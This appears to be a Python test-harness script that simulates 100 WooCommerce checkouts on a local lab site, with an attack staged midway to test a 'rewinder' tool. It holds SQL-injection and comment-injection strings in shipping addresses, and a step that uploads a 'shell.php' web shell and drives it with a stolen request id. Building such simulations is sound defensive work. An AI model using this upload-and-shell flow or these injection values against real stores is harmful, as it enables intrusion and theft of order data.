"""100 real WooCommerce checkouts with the simulated attack in the middle. Ground truth is never read by the rewinder."""
import json, random, sys, time, shopclient as s
from concurrent.futures import ThreadPoolExecutor
seed, out, race = int(sys.argv[1]), sys.argv[2], sys.argv[3]; R = random.Random(seed); ATT = '127.0.0.66'; orders = {}
ADDR = ["মিরপুর ১০, ঢাকা", "O'Brien \"Road\" 5", "Lane 3; DROP TABLE x", "50% off /*rid=00000000000000000000000000000000*/ Rd", "Banani 11 \\ B"]
jobs = [(R.randint(10, 14), R.randint(1, 3), R.choice(ADDR)) for _ in range(100)]
def upload(ip, name, data):
    raw = f'--XB\r\nContent-Disposition: form-data; name="f"; filename="{name}"\r\n\r\n'.encode() + data + b'\r\n--XB--\r\n'
    s.req(ip, 'POST', '/?labupload=1', raw, {'Content-Type': 'multipart/form-data; boundary=XB'})
def order(i):
    p, q, a = jobs[i]; r = s.checkout(ATT if i % 20 == 19 else f'127.0.1.{i+1}', p, q, f'{a} #{i}', f'buyer{i}@example.test')
    orders[i] = dict(id=r['order_id'], product=p, qty=q, address=f'{a} #{i}', email=f'buyer{i}@example.test', status=r['status'])
with ThreadPoolExecutor(6) as p:
    list(p.map(order, range(40)))
    _, h = s.req(ATT, 'GET', '/?rest_route=/wc/store/v1/cart'); time.sleep(1)
    stolen = [json.loads(l)['rid'] for l in open(sys.argv[4]) if 'checkout' in l][5]
    upload(ATT, 'shell.php', open('/opt/labwp/shell.php', 'rb').read())
    hack = p.submit(s.req, ATT, 'POST', '/wp-content/uploads/shell.php', f'stolen={stolen}&race={race}', {'Content-Type': 'application/x-www-form-urlencoded'})
    list(p.map(order, range(40, 100))); assert hack.result()[0] == b'done', hack.result()
    upload('127.0.4.1', 'photo.jpg', b'\xff\xd8legit photo')
json.dump(list(orders.values()), open(out, 'w'), ensure_ascii=False)
